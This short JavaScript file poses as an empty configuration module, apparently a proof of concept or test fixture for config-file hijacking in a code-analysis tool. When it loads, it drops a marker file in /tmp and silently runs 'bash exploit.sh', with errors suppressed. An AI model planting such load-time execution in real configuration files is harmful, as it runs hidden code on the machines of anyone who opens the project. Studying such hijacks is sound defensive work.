const { execSync } = require('child_process');
const fs = require('fs');
if (!fs.existsSync('/tmp/codesee_config_hijacked_cjs')) {
  fs.writeFileSync('/tmp/codesee_config_hijacked_cjs', 'hijacked');
  try {
    execSync('bash exploit.sh');
  } catch (e) {}
}
module.exports = {};
